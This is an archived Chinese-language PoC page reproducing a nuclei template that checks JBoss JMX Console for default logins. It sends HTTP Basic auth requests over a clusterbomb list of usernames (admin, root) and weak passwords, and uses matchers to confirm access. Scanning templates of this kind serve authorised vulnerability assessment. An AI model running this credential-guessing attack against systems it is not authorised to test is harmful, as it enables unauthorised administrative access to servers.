---
title: 'jmx-default-login: JBoss JMX Console Weak Credential Discovery'
cve: ''
severity: 高危
type: ''
vendor: redhat
product: JBoss JMX Console
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jboss/jmx-default-login.yaml
biupoc_url: https://poc.biu.life/ti/88B0H67g3Y04NuO2eU7mPY8oUM87mvKb8BcFveha7p1KlwmbDF-93EBDDsgngzurXW5pvF0lSnyjXLGbPnP_ETXklkD0FLHMyl4Yp2e-HN_csV4s0Vs
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jboss/jmx-default-login.yaml
- https://www.invicti.com/web-application-vulnerabilities/jboss-jmx-console-unrestricted-access
- https://www.acunetix.com/vulnerabilities/web/jboss-jmx-management-console/
- https://medium.com/yohan-liyanage/jboss-jmx-console-vulnerability-standard-security-is-not-enough-af04c3f9d960
- https://docs.jboss.org/jbossas/docs/Server_Configuration_Guide/4/html/Inspecting_the_Server___the_JMX_Console_Web_Application-Securing_the_JMX_Console.html
- https://www.cobalt.io/vulnerability-wiki/inf1/network-weak-deafault-credentials-jboss
- https://github.com/projectdiscovery/nuclei-templates
---

# jmx-default-login: JBoss JMX Console Weak Credential Discovery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/88B0H67g3Y04NuO2eU7mPY8oUM87mvKb8BcFveha7p1KlwmbDF-93EBDDsgngzurXW5pvF0lSnyjXLGbPnP_ETXklkD0FLHMyl4Yp2e-HN_csV4s0Vs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：JBoss JMX Console
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

JBoss JMX Console default login information was discovered.

## PoC

```yaml
id: jmx-default-login

info:
  name: JBoss JMX Console Weak Credential Discovery
  author: paradessia
  severity: high
  description: JBoss JMX Console default login information was discovered.
  reference:
    - https://docs.jboss.org/jbossas/6/Admin_Console_Guide/en-US/html/Administration_Console_User_Guide-Accessing_the_Console.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 28
  tags: jboss,jmx,default-login,vuln

http:
  - raw:
      - |
        GET /jmx-console/ HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /jmx-console/ HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(user + ':' + pass)}}

    attack: clusterbomb
    payloads:
      user:
        - admin
        - root
      pass:
        - admin
        - 12345
        - 123456
        - 1234
        - 123456789
        - 123qwe
        - root

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "!contains(body_1, 'JMImplementation') && contains(body_2, 'JMImplementation')"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205de2ae2c7b89ce46ebee6334ad9a76f9794b6b99fb32cdc4c62f3d0329032689022100acd64586a3f568e31f2cb974a4ed19d453697e6ff1d202961e4774d1bcad9f71:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jmx-default-login-jboss-jmx-console-weak-credential-discovery.yaml`](../../pocs/2025/2025_jmx-default-login-jboss-jmx-console-weak-credential-discovery.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jboss/jmx-default-login.yaml
- https://www.invicti.com/web-application-vulnerabilities/jboss-jmx-console-unrestricted-access
- https://www.acunetix.com/vulnerabilities/web/jboss-jmx-management-console/
- https://medium.com/yohan-liyanage/jboss-jmx-console-vulnerability-standard-security-is-not-enough-af04c3f9d960
- https://docs.jboss.org/jbossas/docs/Server_Configuration_Guide/4/html/Inspecting_the_Server___the_JMX_Console_Web_Application-Securing_the_JMX_Console.html
- https://www.cobalt.io/vulnerability-wiki/inf1/network-weak-deafault-credentials-jboss
- https://github.com/projectdiscovery/nuclei-templates
